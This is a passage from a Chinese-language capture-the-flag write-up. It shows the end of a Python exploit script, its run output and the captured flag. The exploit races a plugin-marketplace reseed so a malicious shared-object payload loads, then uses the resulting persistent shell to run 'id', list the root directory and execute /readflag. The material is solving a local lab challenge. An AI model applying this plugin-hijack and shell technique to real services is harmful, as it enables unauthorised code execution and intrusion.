        wave_n = int(args[args.index("--waves") + 1])
    name, out = exploit(base, names, payload, waves=wave_n)
    if not name:
        print("[!] failed")
        return 3
    with open(os.path.join(HERE, "shell.txt"), "w", encoding="utf8") as f:
        f.write(f"PLUGIN={name}\nBASE={base}\n")
    with open(os.path.join(HERE, "flow_output.txt"), "w", encoding="utf8") as f:
        f.write(out)
    print(f"\n[+] persistent shell: python exploit.py {base} --run {name} '<cmd>'")
    print("=" * 70)
    print(out[:2500])
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

运行输出：

```text
[*] payload payload_raw.so 18984B sha256=80d5de7b11b1edc3674530c7140302d9a17ccc1a65663b54137dbb4cd55e3753
[*] base=http://127.0.0.1:18090
[*] market: {"ok": true, "plugins": [{"approved": true, "name": "echo", "sha": "5d42defbbbba", "version": "official"}]}
[*] candidate names: ['echo']

[*] wave 0: arming reseed on ['echo']
    echo: approved=True
[*] wave 0: racing 1 names
    [echo] lead=20ms
[+] echo: payload executed

[+] persistent shell: python exploit.py http://127.0.0.1:18090 --run echo '<cmd>'
======================================================================
[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-0.so selflen=18984 ===
--- .in ---
id; echo ---; cat /flag* 2>/dev/null; echo ---; ls -la /
--- exec ---
uid=1000(app) gid=1000(app) groups=1000(app)
---
---
total 36
...
-r--------   1 root root    30 Oct 16 10:54 flag
-r-sr-xr-x   1 root root 14512 Oct 12 14:05 readflag

# 取旗（同一持久路径，--run echo 第二次调用）
[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-1.so selflen=18984 ===
--- .in ---
/readflag; echo RC=True; /readflag 2>&1 | xxd | head -4
--- exec ---
susctf{CH1REldENa31f3fa3ba5d6}RC=True
sh: 1: xxd: not found
```

## 最终 Flag

```text
susctf{CH1REldENa31f3fa3ba5d6}
```
